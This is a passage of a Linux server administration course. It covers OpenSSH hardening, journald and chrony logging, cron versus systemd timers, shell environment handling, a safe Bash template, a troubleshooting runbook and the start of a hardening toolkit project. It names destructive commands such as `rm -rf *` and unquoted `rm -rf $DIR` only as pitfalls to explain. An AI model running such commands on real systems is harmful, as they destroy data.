    IdentitiesOnly yes
    ForwardAgent no
```

> **Security Warning — Never Enable `ForwardAgent yes` to Untrusted/Shared Hosts:** A compromised root user on the jump host can hijack your forwarded SSH agent socket to authenticate as you to every internal server or Git repo. **`ProxyJump` (`-J`)** keeps private-key signing strictly on your local laptop!

*Server drop-in:* `/etc/ssh/sshd_config.d/99-nexus-hardening.conf` *(Note: OpenSSH reads the **first match wins** across `.d` files—`00-` wins over `99-` if a cloud-init `50-cloud-init.conf` sets `PasswordAuthentication yes`! Always verify effective config with `sudo sshd -T`.)*

```text
# Verified against OpenSSH 9.6p1 (Ubuntu 24.04) and 10.2p1 (Ubuntu 26.04)
# Validate BEFORE reloading: sudo sshd -t && sudo sshd -T | grep -E 'permitroot|passwordauth|kbdint|allowgroups'
# Note: Use prefix 01- if /etc/ssh/sshd_config.d/50-cloud-init.conf overrides settings!

PermitRootLogin no
PasswordAuthentication no
KbdInteractiveAuthentication no
PermitEmptyPasswords no
PubkeyAuthentication yes
AuthenticationMethods publickey
AllowGroups nexusops
MaxAuthTries 3
MaxSessions 4
LoginGraceTime 30
ClientAliveInterval 300
ClientAliveCountMax 2
X11Forwarding no
AllowAgentForwarding no
AllowTcpForwarding local
PermitUserEnvironment no
LogLevel VERBOSE
```

> **Lockout Prevention Protocol:** Never reload SSH and immediately log out. Open **Terminal 2**, run `sudo sshd -t`, reload (`sudo systemctl reload ssh` or `restart ssh.socket`), and **successfully log in from Terminal 2** while keeping Terminal 1 open as your rollback session!

---

## 1.14 Log Management, `journalctl`, `rsyslog`, and Time Sync (Topic 16)

### A. Logging Architecture

```mermaid
flowchart LR
    APPS["App stdout/stderr & syslog()"] --> JD["systemd-journald (Binary Journal, Structured Fields)"]
    KERN["Kernel Ring Buffer (kmsg)"] --> JD
    JD --> DISK["/var/log/journal/ (Persistent, Rate-Limited)"]
    JD -. "Optional forward" .-> RS["rsyslog -> /var/log/{auth,syslog}.log"]
    RS --> LR["logrotate (compress, size/daily, copytruncate/reload)"]
    DISK -. "Phase 14 Shipping" .-> OBS["Loki / Elasticsearch / Vector / Promtail"]
```

> **Legacy vs. Modern Shift — Ubuntu 26.04 Switches Default NTP to `chrony`:**  
> Accurate UTC timestamps across nodes are mandatory for correlating logs, validating TLS/JWTs, and running `etcd`/Kafka. While Ubuntu 24.04 defaults to `systemd-timesyncd`, **Ubuntu 26.04 LTS defaults to `chrony` 4.8** with authenticated **NTS (Network Time Security)** enabled via `/etc/chrony/sources.d/ubuntu-ntp-pools.sources`.

### C. High-Signal `journalctl` & Time Verification Commands

```bash
# Ensure persistent journald storage survives reboots
# /etc/systemd/journald.conf.d/10-nexus.conf:
#   [Journal]
#   Storage=persistent
#   SystemMaxUse=2G
#   MaxRetentionSec=30day

# Filter by unit, boot, time window, priority (0=emerg .. 7=debug)
sudo journalctl -u nexus-app.service --since "2 hours ago" -p warning --no-pager
sudo journalctl -b -1 -p err --no-pager          # Errors from the PREVIOUS crashed boot!
sudo journalctl -u ssh -u ssh.socket -f           # Live tail SSH auth events
sudo journalctl --disk-usage
sudo journalctl --vacuum-time=14d

# Verify UTC clock synchronization (Ubuntu 26.04 chrony vs 24.04 timesyncd)
timedatectl status
chronyc tracking 2>/dev/null || timedatectl timesync-status
```

---

## 1.15 Cron Jobs vs. `systemd` Timers (Topic 17)

### A. Understanding Cron's Hidden Pitfalls

`cron` parses 5 time fields plus command: `minute hour day-of-month month day-of-week command`. **Three classic production outages caused by naive cron entries:**
1. **Minimal `PATH`:** Cron runs with `/usr/bin:/bin`, breaking scripts expecting `/usr/local/bin` or venvs.
2. **Silent overlapping runs:** If a job scheduled every 5 minutes takes 7 minutes, duplicate processes pile up until RAM/CPU collapses—always wrap with **`flock -n`**.
3. **Missed runs during downtime:** If a host reboots at 02:00, a `02:00` cron job is skipped silently (`anacron` or `systemd` `Persistent=true` fixes this!).

```cron
# /etc/cron.d/nexus-toolkit (requires username column; mode 0644, root:root)
SHELL=/bin/bash
PATH=/usr/local/sbin:/usr/local/bin:/usr/sbin:/usr/bin:/sbin:/bin
MAILTO=""

# Run health probe every 5 minutes, prevent overlap with flock, log via logger to journald
*/5 * * * * nexusops /usr/bin/flock -n /run/lock/nexus-health.lock /opt/nexus-toolkit/bin/syshealth.sh --json | /usr/bin/logger -t nexus-health
```

### E. Trade-Off: `cron` vs. `systemd` Timers

| Dimension | `cron` (`/etc/cron.d`) | `systemd` `.timer` + `.service` |
| :--- | :--- | :--- |
| **Missed-run catchup** | No (needs `anacron`) | Built-in `Persistent=true` |
| **Sub-minute scheduling** | No (min 1 minute) | Yes (seconds/milliseconds) |
| **Jitter / thundering herd** | Manual `sleep $((RANDOM % 60))` | Built-in `RandomizedDelaySec=120` |
| **Resource limits & sandboxing** | Manual `ulimit` / `flock` | Full `MemoryMax=`, `CPUQuota=`, `ProtectSystem=`, auto no-overlap |
| **Observability** | Scatters mail/syslog | Unified `systemctl list-timers --all` + `journalctl -u` |
| **Portability (Alpine/minimal containers)** | Available everywhere | Requires `systemd` PID 1 |

**Engineering Verdict:** Prefer **`systemd` timers** on modern Linux VMs/servers (Ubuntu/Debian/RHEL). Keep `cron` only for legacy compatibility or lightweight non-`systemd` containers (and even in Kubernetes, graduate to **`CronJob`** in Phase 12).

---

## 1.16 Environment Variables and Shell Startup Order (Topic 18)

### A. Fundamentals

An **environment variable** is a key–value pair passed from a parent process to its children via the `execve()` environment array (viewable in `/proc/<pid>/environ`). A plain **shell variable** (`FOO=bar`) stays *local to the current shell*; **`export FOO=bar`** promotes it into the environment inherited by child processes.

**Shell Initialization Order (Why "`JAVA_HOME` works interactively but fails in cron/systemd!"):**

| Invocation Type | Files Sourced (Bash) | Typical Example |
| :--- | :--- | :--- |
| **Interactive Login** | `/etc/profile` → `/etc/profile.d/*.sh` → first of `~/.bash_profile`, `~/.bash_login`, `~/.profile` | SSH login session |
| **Interactive Non-Login** | `/etc/bash.bashrc` → `~/.bashrc` | Opening a new GUI terminal tab |
| **Non-Interactive Non-Login** | None automatically (inherits parent env + optional `$BASH_ENV`) | **`cron`, `systemd`, CI/CD scripts, Ansible!** |

```bash
# Inspect environment safely (avoid printing secrets in shared logs/CI!)
printenv PATH HOME LANG
env | sort | grep -vE 'SECRET|TOKEN|PASSWORD|KEY'   # Safer listing

# System-wide static env (NOT a shell script — KEY=value only, no export!)
# /etc/environment

# Proper secret delivery for services: root-owned 0600 file read by systemd EnvironmentFile=
# Note: /proc/<pid>/environ is readable by same UID and root — never put secrets on CLI args (ps aux exposes argv!)
```

> **Security Rule:** **Never pass secrets as command-line flags** (`--db-password=xyz`), because **every local user** can read `/proc/<pid>/cmdline` via `ps aux`! Use `EnvironmentFile=` (`0600`), mounted secret files, or a secrets manager (AWS Secrets Manager / HashiCorp Vault in Phases 11 & 15).

---

<!-- SOURCE: chapters/phase_01_linux/04_part4_bash_and_troubleshooting.md -->

# Phase 01 (Part 4) — Bash 5.3 Scripting Foundations and Linux Troubleshooting

## 1.17 Bash Scripting for Production Automation (Topic 19)

### A. Fundamentals

Bash is the **glue language** of Linux administration, container entrypoints, and CI/CD steps. We dive deeper into Bash + Python automation architecture in **Phase 04**; here we establish the **safe, production-grade Bash subset** required to build the Phase 01 toolkit without shooting yourself in the foot.

**Why "quick" Bash scripts fail in production:**
1. Missing `set -euo pipefail`: a failed `cd /missing/dir` causes `rm -rf *` to wipe the **wrong directory**.
2. Unquoted expansions (`rm -rf $DIR`): spaces or glob characters split into multiple arguments (`word splitting` + `pathname expansion`).
3. Using `[ $x = "ok" ]` instead of `[[ "$x" == "ok" ]]`: crashes on empty strings or spaces.
4. Ignoring `trap` cleanup: leaves temp files, lock files, or half-written state on errors/signals.

### C. Production-Grade Bash 5.3 Template

> **Modern Bash 5.3 Note (Ubuntu 26.04 ships 5.3.9; RHEL 10/Ubuntu 24.04 ship 5.2.x):**  
> Bash 5.3 introduces **current-shell command substitution** (`${ cmd; }` and `${| cmd; }`), avoiding a `fork()` subshell for high-frequency loops! However, if your scripts must also run on Ubuntu 24.04 (`5.2.21`) or Debian 13 (`5.2.37`), **stick to portable Bash 5.x syntax (`$(cmd)`)** and declare the minimum compatible version in your README.

```bash
#!/usr/bin/env bash
# Verified portable on GNU Bash 5.2+ and 5.3+ (Ubuntu 24.04 / 26.04, Debian 13, RHEL 10)
set -Eeuo pipefail
IFS=$'\n\t'

readonly SCRIPT_NAME="$(basename "${BASH_SOURCE[0]}")"
TMP_DIR=""

log_info()  { printf '%s [INFO]  %s: %s\n' "$(date -u +'%Y-%m-%dT%H:%M:%SZ')" "${SCRIPT_NAME}" "$*" >&2; }
log_error() { printf '%s [ERROR] %s: %s\n' "$(date -u +'%Y-%m-%dT%H:%M:%SZ')" "${SCRIPT_NAME}" "$*" >&2; }

cleanup() {
  local rc=$?
  if [[ -n "${TMP_DIR}" && -d "${TMP_DIR}" ]]; then
    rm -rf -- "${TMP_DIR}"
  fi
  return "${rc}"
}
trap cleanup EXIT
trap 'log_error "Line ${LINENO}: command failed (exit $?)"' ERR

main() {
  local dry_run=0
  local target=""

  while getopts ":nt:h" opt; do
    case "${opt}" in
      n) dry_run=1 ;;
      t) target="${OPTARG}" ;;
      h) printf 'Usage: %s [-n] -t <target>\n' "${SCRIPT_NAME}"; return 0 ;;
      :) log_error "Option -${OPTARG} requires an argument"; return 2 ;;
      \?) log_error "Unknown option: -${OPTARG}"; return 2 ;;
    esac
  done

  if [[ -z "${target}" ]]; then
    log_error "Missing required -t <target>"
    return 2
  fi

  # Associative array (Bash 4+) and safe double-quoted expansion
  local -A thresholds=( [cpu]=85 [mem]=90 [disk]=85 )
  TMP_DIR="$(mktemp -d)"

  # Always double-quote arrays when iterating: "${arr[@]}"
  local -a services=(sshd chronyd systemd-journald)
  for svc in "${services[@]}"; do
    log_info "target=${target} svc=${svc} disk_limit=${thresholds[disk]}% dry_run=${dry_run}"
  done
}

main "$@"
```

### Mandatory `set -euo pipefail` Gotchas (Read Carefully!)

- **`set -e` does NOT trigger** inside `if cmd; then`, `cmd || true`, or left-hand sides of `&&`/`||`.
- **`grep` returns exit code `1` when zero lines match**, which aborts a `set -e` script! Guard intentional non-matches with `grep ... || true` or check explicitly inside `if`.
- **`head` / `SIGPIPE` with `pipefail`:** `cat bigfile | head -n 5` can return `141` (`SIGPIPE`) when `head` closes the pipe early! Prefer `head -n 5 bigfile` or `awk 'NR<=5'`.
- **Static analysis:** Run **`shellcheck`** on every script before committing (automated inside GitHub Actions in Phase 07!).

### E. When to Stop Using Bash and Switch to Python (or Go)

| Use **Bash** when... | Switch to **Python / Go** when... |
| :--- | :--- |
| Orchestrating existing CLI tools (`systemctl`, `rsync`, `tar`, `df`) | Parsing/building nested JSON, YAML, or calling REST APIs with retries |
| Short (< ~150 lines), linear ops wrappers, container entrypoints | Complex data structures, concurrent I/O, unit-test-heavy logic |
| Target host lacks Python runtime | Maintainability across a team of software/AI engineers matters |

---

## 1.18 Systematic Linux Troubleshooting Methodology (Topic 20)

### A. Never Guess — Use the USE Method & 5-Minute Triage Ladder

Inspired by Brendan Gregg's **USE Method**, inspect every hardware/OS resource (CPU, Memory, Disk I/O, Network, File Descriptors, Inodes) along three axes:
- **U — Utilization:** % of time busy or capacity allocated (e.g., disk 92% used, CPU 98% busy).
- **S — Saturation:** queued work waiting for the resource (e.g., load average > vCPU count, `vmstat` `r` > cores, disk `avgqu-sz`).
- **E — Errors:** kernel/driver/app error counters (OOM kills, dropped NIC packets, I/O errors, TLS failures).

### B. Incident Triage Decision Flowchart

```mermaid
flowchart TD
    START["Alert: Host Down / Slow / App Failing"] --> REACH{"Can you SSH in?"}
    REACH -- "No" --> CONS["Check Cloud Serial Console / Security Group / ssh.socket / Host Memory Exhaustion"]
    REACH -- "Yes" --> TRIAGE["60-Second Triage: uptime, dmesg -T, vmstat 1 3, free -h, df -hT, df -ih, systemctl --failed"]
    TRIAGE --> SIG{"Primary Anomaly?"}
    SIG -- "Disk or Inode 100%" --> DISK["du -xh /var, lsof +L1 (deleted open files), journalctl --vacuum-size"]
    SIG -- "Mem low / exit 137" --> MEM["journalctl -k OOM, ps --sort=-rss, inspect JVM -Xmx / Python mmap / cgroup memory.max"]
    SIG -- "High Load / CPU" --> CPU["Check vmstat r vs b: r high = CPU burn (top/perf/py-spy); b high = I/O wait (iostat -xz)"]
    SIG -- "Service Failed" --> SVC["systemctl status <unit>, journalctl -u <unit> -n 100, strace/ldd/permissions/AppArmor"]
    SIG -- "Port / Network Error" --> NET["ss -tlnp, firewall (ufw/nft), DNS /etc/resolv.conf -> escalate to Phase 02"]
```

### F. Runbook: Top 10 Production Linux Failure Scenarios

| # | Symptom | Likely Root Cause | First Diagnostic Command | Safe Remediation |
| :---: | :--- | :--- | :--- | :--- |
| 1 | `No space left on device` (yet `df -h` shows 40% free!) | **Inode exhaustion** (millions of tiny session/cache files) | `df -ih` + `find /var -xdev -printf '%h\n' \| sort \| uniq -c \| sort -rn \| head` | Purge stale cache dir (`find ... -delete` — faster than `rm *` which hits `ARG_MAX`) |
| 2 | `df -h` 100% after deleting big log | **Deleted-but-open file descriptor** | `sudo lsof +L1` | Truncate `: > /proc/<pid>/fd/<fd>` or `systemctl reload <svc>` |
| 3 | Service killed silently with **exit `137`** | **OOM killer** (host or cgroup v2 `memory.max`) | `sudo journalctl -k -g "Out of memory\|Killed"` | Right-size `-Xmx` / worker count / `MemoryMax=`; fix leak |
| 4 | Load avg `25.0` on 4-core VM, CPU only `10%` | Processes stuck in **`D` state** (hung NFS/disk/I/O) | `vmstat 1 5` (check `b`, `wa`) + `ps -eo stat,pid,wchan,comm \| awk '$1~/D/'` | Check storage/NFS health; soft-unmount/reboot if hardware dead |
| 5 | `Address already in use` | Orphaned process or duplicate unit bound to port | `sudo ss -tlnp 'sport = :8080'` | Stop conflicting unit cleanly; verify `Restart=` loop isn't thrashing |
| 6 | SSH port edited in `sshd_config`, still listening on `22` | **Ubuntu 24.04+/26.04+ `ssh.socket` activation** | `sudo systemctl status ssh.socket` + `sudo ss -tlnp` | Add `ssh.socket` drop-in clearing `ListenStream=`, `daemon-reload`, restart socket |
| 7 | `Permission denied` despite `0644` / `0755` | Missing parent **`x`**, **AppArmor/SELinux**, or read-only mount (`ro`) | `namei -l /path/to/file`, `aa-status` / `getenforce`, `findmnt` | Fix dir execute bit, LSM label (`restorecon`), or remount error cause |
| 8 | VM drops into **Emergency Mode** on boot | Broken **`/etc/fstab`** UUID or detached data volume | Console: `journalctl -xb` + `cat /etc/fstab` | Comment bad line / add `nofail`; test with `sudo findmnt --verify` |
| 9 | TLS cert / JWT / `etcd` auth suddenly failing | **Clock skew** (`chrony` / NTP broken or VM resume drift) | `timedatectl status` + `chronyc sources -v` | Restart `chrony`, verify UDP/123 (and TCP/4460 for NTS) outbound |
| 10 | Script works in SSH, fails in `cron` / `systemd` | Missing `PATH`, env vars, or `/bin/sh` (`dash`) bashisms | Run with `env -i /bin/sh -c '<cmd>'` | Use `#!/usr/bin/env bash`, absolute paths, explicit `PATH` / `EnvironmentFile=` |

### The 60-Second Linux Triage Checklist (Keep Ready for On-Call)

```bash
uptime                                   # 1. Load averages vs vCPU count (nproc)
dmesg -T --level=err,warn | tail -n 20   # 2. Kernel/OOM/disk/hardware errors
vmstat 1 5                               # 3. Run queue (r), D-state (b), swap (si/so), CPU (us/sy/id/wa/st)
free -h                                  # 4. Available memory & swap pressure
df -hT && df -ih                         # 5. Byte space AND inode utilization
iostat -xz 1 3                           # 6. Disk latency (await) & saturation (%util)
ss -s && ss -tlnp                        # 7. Socket summary & listening ports
systemctl --failed --no-pager            # 8. Failed systemd units
journalctl -p err --since "30 min ago" --no-pager | tail -n 30
```

---

<!-- SOURCE: chapters/phase_01_linux/05_industry_tradeoffs_best_practices.md -->

# Phase 01 (Part 5) — Industry Application, Trade-Off Analyses, and Production Best Practices

## 1.19 Industry-Level Application (Section D)

Linux fundamentals are applied differently depending on company maturity, compliance exposure, and workload profile. Understanding *why* prevents over-engineering at a 5-person startup and under-engineering at a regulated bank.

| Organization / Workload | Dominant Linux Choice | Operational Pattern |
| :--- | :--- | :--- |
| **Startups (Seed–Series A)** | Ubuntu 26.04 / 24.04 LTS on cloud VMs or managed containers | Fast baseline hardening (SSH keys, UFW, `unattended-upgrades`), `systemd` units or Docker Compose; avoid custom kernel/SELinux forks until scale demands it |
| **B2B SaaS Companies** | Ubuntu LTS / Amazon Linux 2023 immutable Golden AMIs | Packer-baked OS images + SSM Session Manager (no public SSH port 22), centralized `journald` shipping, strict cgroup v2 memory caps |
| **FinTech / Regulated Banks** | RHEL 10.3 / 9.9 (FIPS mode, STIG/CIS benchmarks) | Mandatory **SELinux Enforcing**, AIDE file-integrity monitoring, immutable `/boot` + auditd (`ausearch`), dual-approval break-glass root, signed SSH user certs |
| **Product Engineering Orgs** | Mixed Ubuntu/AL2023 fleets + Debian-slim containers | Standardized `/opt` layout, reproducible `apt`/`dnf` mirrors, automated `shellcheck` gates in CI, fleet-wide `chrony` NTS sync |
| **Large Enterprises** | RHEL 10 Image Mode (`bootc`) or Talos/Flatcar immutable Linux | OS treated as a signed, versioned container image deployed via GitOps; zero interactive SSH in production |
| **Cloud-Native / Microservices** | Minimal container-optimized host OS (Bottlerocket, AL2023, COS) | Read-only root FS, `ephemeral` worker nodes replaced rather than patched in place ("cattle, not pets") |
| **AI / GPU Infrastructure** | Ubuntu 26.04 / 24.04 LTS (`glibc`!) + NVIDIA driver / CUDA stack | Large NVMe scratch disks on **XFS**, `hugepages`, NUMA pinning, GPU device node permissions (`/dev/nvidia*`), `/dev/shm` sizing for PyTorch DataLoaders, high `LimitNOFILE` & `LimitMEMLOCK` |

> **AI Engineering Reality Check:** Even in Kubernetes GPU clusters (Phases 17–18), almost every high-severity training/inference node failure traces back to Linux: CUDA/kernel driver mismatch after an unintended `unattended-upgrades` kernel bump (always `apt-mark hold` matched kernel/driver packages unless coordinated!), `/dev/shm` defaulting to 64 MB inside containers causing PyTorch NCCL crashes, or Page Cache eviction starving host RAM during safetensors weight loading.

---

## 1.20 Comprehensive Trade-Off Analyses (Section E)

### E.1 Server OS Selection: Ubuntu LTS vs. Debian vs. RHEL vs. Alpine

| Dimension | Ubuntu 26.04 / 24.04 LTS | Debian 13.8 (*Trixie*) | RHEL 10.3 | Alpine 3.25.1 |
| :--- | :--- | :--- | :--- | :--- |
| **Ecosystem / AI Support** | **Best** (NVIDIA/CUDA/cloud first-class) | Very good | Strong enterprise ISV support | Weak for Python/AI (`musl` wheel gaps) |
| **Security & Compliance** | AppArmor, FIPS/CIS via Ubuntu Pro | AppArmor, conservative patching | **Best-in-class** SELinux, FIPS, post-quantum, Image Mode | Minimal attack surface (small pkg count) |
| **Stability & Lifecycle** | 5 yrs free (10 yrs Pro ESM) | ~5 yrs LTS community | 10 yrs commercial SLA | ~2 yrs per minor branch |
| **Image Footprint** | Medium (~28–75 MB container) | Small slim (~28 MB) | UBI-minimal available (~35–80 MB) | **Tiny (~5–8 MB)** |
| **License / Support Cost** | Free (Pro optional) | Free | Paid subscription (Rocky/Alma free clones) | Free |
| **Ops Complexity** | Low | Low | Medium (SELinux policy tuning) | Low–Medium (`musl`/BusyBox quirks) |

**Decision Rule:** Default to **Ubuntu 26.04 LTS** (or 24.04 where vendor certs lag) for cloud VMs and GPU/AI nodes; **Debian 13 slim** for Python/JVM container bases; **RHEL 10.3** (or Rocky/Alma) for FIPS/regulated enterprises; **Alpine 3.25.1** strictly for static binaries (Go/Rust) or minimal proxies/tools with zero `glibc` dependencies.

### E.2 Storage Filesystems: `ext4` vs. `XFS` vs. `btrfs`

| Criterion | `ext4` | `XFS` | `btrfs` |
| :--- | :--- | :--- | :--- |
| **Throughput (large sequential / AI datasets)** | Good | **Excellent** | Good |
| **Metadata concurrency** | Good | **Excellent** | Moderate |
| **Offline shrink capability** | **Yes** | **No** | Yes (online) |
| **Native snapshots & checksums** | No (pair with LVM) | No (pair with LVM) | **Yes** |
| **Database random-write risk** | Very low | Very low | Higher (CoW fragmentation unless `nodatacow`) |

**Decision Rule:** Use **`ext4` + LVM** on OS root and general-purpose app hosts; **`XFS`** on high-IOPS PostgreSQL/Kafka/ML-dataset volumes where you only ever grow capacity; **`btrfs`** primarily on developer laptops, snapshot backup targets, or specialized hosts.

### E.3 Remote Access Strategy: Static SSH Keys vs. SSH CA Certificates vs. AWS SSM

| Criterion | Static `~/.ssh/authorized_keys` | SSH CA Short-Lived Certs | Cloud Agent (AWS SSM / IAP) |
| :--- | :--- | :--- | :--- |
| **Inbound TCP/22 required?** | Yes (bastion/VPN) | Yes (bastion/VPN) | **No** (outbound HTTPS only) |
| **Offboarding / Key revocation** | **Hard** (must scrub every host) | **Automatic** (TTL expires in hours!) | **Instant** (IAM revoke) |
| **Auditability** | Basic (`LogLevel VERBOSE`) | Strong (cert principal + ID) | **Excellent** (session logs to S3/CloudWatch) |
| **Setup complexity** | Very low | Medium (Vault/Step CA) | Low inside AWS |

**Decision Rule:** Use **Ed25519 keys + `ProxyJump`** for small labs/bootstrapping (Phase 01), **SSH CA certificates** (HashiCorp Vault in Phase 15) for hybrid fleets, and **SSM Session Manager** (Phase 11) in AWS production where eliminating port 22 altogether satisfies zero-trust audits.

### E.4 Service Manager: `systemd` vs. OpenRC (and `cron` vs. `systemd` Timers)

- **`systemd` (Ubuntu, Debian, RHEL):** richer cgroups v2, sandboxing, socket activation, unified `journalctl`, native timers (`Persistent=true`, `RandomizedDelaySec=`), soft-reboot. Choose for **all production VMs and bare-metal servers**.
- **OpenRC (Alpine):** tiny, simple, zero `systemd` footprint. Acceptable in lightweight appliances or niche VMs; unnecessary inside single-process containers (where PID 1 should be the app or `tini`).

### E.5 Automation Language: Bash vs. Python

- **Bash 5.2+/5.3+:** lowest friction for calling OS CLIs (`systemctl`, `df`, `tar`, `rsync`, `sshd -T`), zero extra runtime dependency. Fragile past ~150 lines or with nested JSON/HTTP retries.
- **Python 3.13/3.14:** strongly preferable for APIs, JSON/YAML transformations, concurrency, exception hierarchies, and pytest-driven unit tests (covered in **Phase 04**).

---

## 1.21 Production Best Practices Checklist (Section G)

### Security
- [ ] **No root SSH, no password auth, no DSA keys**; enforce `Ed25519` keys + `AllowGroups` + `LogLevel VERBOSE`.
- [ ] Verify effective OpenSSH settings via `sudo sshd -t && sudo sshd -T` (watch `50-cloud-init.conf` first-match-wins!).
- [ ] Check **`ssh.socket` ListenStream** whenever changing ports on Ubuntu 24.04 / 26.04.
- [ ] Non-interactive **system accounts** (`--system --shell /usr/sbin/nologin`); zero `NOPASSWD: ALL` in `/etc/sudoers.d/`.
- [ ] **`umask 0027`** for service ops, **`0077`** for diagnostic/backup scripts; `0600` on secrets and private keys.
- [ ] Run every custom service under **`systemd` sandboxing** (`NoNewPrivileges=true`, `ProtectSystem=strict`, `PrivateTmp=true`, `CapabilityBoundingSet=`).
- [ ] Keep LSM **enforcing** (`AppArmor` on Ubuntu/Debian; `SELinux` on RHEL/AL2023) — fix policy labels, never disable globally.
- [ ] Never pass secrets in CLI arguments (`ps aux` leaks `argv`); use `0600` `EnvironmentFile=` or secret managers.

### Reliability, Fault Tolerance & High Availability
- [ ] Separate `/var/log` and `/var/lib` mounts on production servers so runaway logs cannot wedge `/`.
- [ ] Always use **UUIDs + `nofail`** in `/etc/fstab` and run `sudo findmnt --verify` before rebooting.
- [ ] Enable **persistent `journald`** with hard caps (`SystemMaxUse=2G`, `MaxRetentionSec=30day`).
- [ ] Configure **`chrony` (NTS)** on Ubuntu 26.04 / RHEL or synchronized NTP on 24.04 so TLS, JWT, and distributed logs never drift.
- [ ] Wrap scheduled `cron` jobs with **`flock -n`**, or migrate to **`systemd` timers** (`Persistent=true`, `RandomizedDelaySec=`).
- [ ] Set `SuccessExitStatus=143` on JVM `systemd` units so graceful `SIGTERM` stops never masquerade as crashes.

### Scalability, Performance & Cost Optimization
- [ ] Size JVM `-Xmx` to ~65–75% of `MemoryMax=` (cgroups v2) leaving headroom for metaspace, buffers, and threads.
- [ ] Monitor **`MemAvailable`** (not `free`), **PSI (`/proc/pressure/*`)**, **inodes (`df -ih`)**, and **disk `await`** (`iostat -xz`).
- [ ] Use **`noatime`** mount option on read-heavy SSD/NVMe data volumes to eliminate unnecessary metadata writes.
- [ ] Avoid oversized idle VMs by tracking actual 95th-percentile CPU, PSS memory, and disk growth before right-sizing (FinOps discipline carried into Phase 11 & 20).
- [ ] Version-control every config, script, and unit file; run `bash -n` and `shellcheck` automatically before rollout (automating manual checks sets up Ansible in Phase 05 and GitHub Actions in Phase 07!).

---

<!-- SOURCE: chapters/phase_01_linux/06_project_01_linux_toolkit.md -->

# Phase 01 (Part 6) — Industry Project 01: NexusOps Linux Server Administration & Automation Toolkit

> **Project Directory:** `projects/phase-01-linux-admin-toolkit/`  
> **Target Environment:** Ubuntu 26.04 LTS (*Resolute Raccoon*) / Ubuntu 24.04 LTS (*Noble Numbat*), cross-compatible with Debian 13 & RHEL 10  
> **Verified Test Harness:** GNU Bash 5.3.20 (offline unit/JSON/bundle tests); Linux-specific commands (`systemctl`, `sshd -T`, `journalctl`, `lsof`) verified against upstream docs for Ubuntu lab VM execution

---

## 1. Business Scenario

**NexusFlow** is a growing B2B SaaS engineering startup preparing to launch its first production environment—beginning with a single cloud compute node (`nexus-app-01`, later joined by Nginx reverse proxies in Phase 02, Ansible fleets in Phase 05, Docker Compose stacks in Phase 09, AWS infrastructure in Phase 11, and Amazon EKS in Phase 12). Before deploying Java 25 / Spring Boot microservices or Python AI services onto this node, the Platform Engineering team must turn a raw Linux image into an **auditable, self-monitoring, hardened server baseline**.

## 2. Business Problem

Ad-hoc manual administration creates five recurring outages on early production servers:
1. Unnoticed disk or **inode exhaustion** takes down databases and Java services overnight.
2. **SSH drift** (cloud-init re-enabling `PasswordAuthentication yes`, `PermitRootLogin`, or Ubuntu `ssh.socket` port mismatches) exposes nodes to credential stuffing.
3. Engineers share generic accounts or grant `NOPASSWD: ALL`, eliminating audit attribution.
4. Crashed daemons remain dead for hours until customers report downtime.
5. During incidents, engineers scramble for 30 minutes running random commands—and accidentally paste secrets into Slack tickets.

## 3. Project Objectives

Deliver a reusable, version-controlled, zero-external-dependency Bash toolkit (`nexus-toolkit`) that:
- Reports CPU load/vCPU saturation, `MemAvailable%`, swap, root disk, failed `systemd` units, and NTP/Chrony sync with **Nagios/Icinga exit codes (`0/1/2/3`)** and **JSON output**.
- Audits **both byte and inode usage**, `journald` footprint, and deleted-but-open file descriptors.
- Audits effective **OpenSSH hardening** (`sshd -T` or offline config files) including `ssh.socket` port mismatches.
- Summarizes security and stability anomalies from `journalctl` or plain auth log files.
- Provisions human ops users (Ed25519 key, locked password) and non-login `--system` accounts idempotently.
- Recovers stopped critical `systemd` units safely with bounded retries and cooldown.
- Packages **mode-`0600` redacted diagnostic bundles** for rapid incident escalation.

## 4. Functional Requirements

| ID | Requirement | Implementing Component |
| :--- | :--- | :--- |
| FR-01 | Host health check returning `0/1/2/3` and valid JSON/text | `bin/syshealth.sh` |
| FR-02 | Real-filesystem byte + inode check, `journald` size, optional `lsof +L1` | `bin/disk_guard.sh` |
| FR-03 | OpenSSH effective-config audit using **first-match-wins** semantics + `ssh.socket` check | `bin/ssh_hardening_check.sh` |
| FR-04 | Event counter for SSH auth failures, invalid users, `sudo` denials, OOM kills, failed units | `bin/log_audit.sh` |
| FR-05 | Idempotent user/service-account onboarding rejecting `root` and DSA keys | `bin/user_onboard.sh` |
| FR-06 | Bounded-retry watchdog for critical `systemd` services (`--dry-run` supported) | `bin/svc_watchdog.sh` |
| FR-07 | Redacted, mode-`0600` `.tar.gz` incident diagnostic bundle | `bin/bundle_diag.sh` |
| FR-08 | Safe `KEY=VALUE` configuration loader (no `source` code execution!) | `lib/common.sh` |

## 5. Non-Functional Requirements

- **Security:** `set -Eeuo pipefail`, strict quoting, no arbitrary `eval`/`source` config execution, `umask 0077` on diagnostics, basic secret redaction, least-privilege `sudoers.d`, `systemd` sandboxing (`ProtectSystem=strict`, `NoNewPrivileges=true`).
- **Portability:** Compatible with GNU Bash 5.2+ and 5.3+ (Ubuntu 24.04/26.04, Debian 13, RHEL 10).
- **Observability:** UTC ISO-8601 timestamps; structured JSON lines consumable by Loki/ELK/Prometheus exporters in Phase 14.
- **Reliability:** Zero-overlap scheduling via `systemd` `.timer` (or `flock` cron fallback), bounded retry cooldowns, deterministic exit codes.
- **Maintainability:** Modular `lib/` helpers separated from `bin/` CLI tools, automated offline unit test suite (`tests/test_toolkit.sh`), `Makefile` lint/test/install targets.
- **Performance:** Each health check executes in `< 1 second` and consumes `< 128 MiB` RAM (`MemoryMax=128M`, `CPUQuota=25%`).

## 6. Technology Selection

| Layer | Choice | Rationale |
| :--- | :--- | :--- |
| Language | GNU Bash 5.2+ / 5.3+ | Native on every target VM; zero extra interpreter/pip dependency; ideal OS CLI glue (Phase 04 introduces Python for API/JSON-heavy automation) |
| Scheduling | `systemd` `.service` + `.timer` | Built-in `Persistent=true`, `RandomizedDelaySec=30`, sandboxing, unified `journald` logs (`cron` provided only as non-`systemd` fallback) |
| Logging | `systemd-journald` + `logrotate` | Structured persistent binary log with hard disk caps; ready for Phase 14 shipping |
| Config format | Restricted `KEY=VALUE` | Eliminates arbitrary shell code injection from config files |
| Testing | Custom Bash harness + `bash -n` + `shellcheck` + Python `json.loads` | Fast offline CI-ready validation without needing root or live VM mutations |

## 7. Architecture Diagram

```mermaid
flowchart TB
    subgraph SCHED["Scheduling & Triggers"]
        TMR["systemd Timer (every 5m, Persistent=true, Jitter=30s)"]
        CRN["Fallback: /etc/cron.d + flock (non-systemd only)"]
        OPS["On-Call Engineer (SSH Ed25519 + scoped sudoers)"]
    end

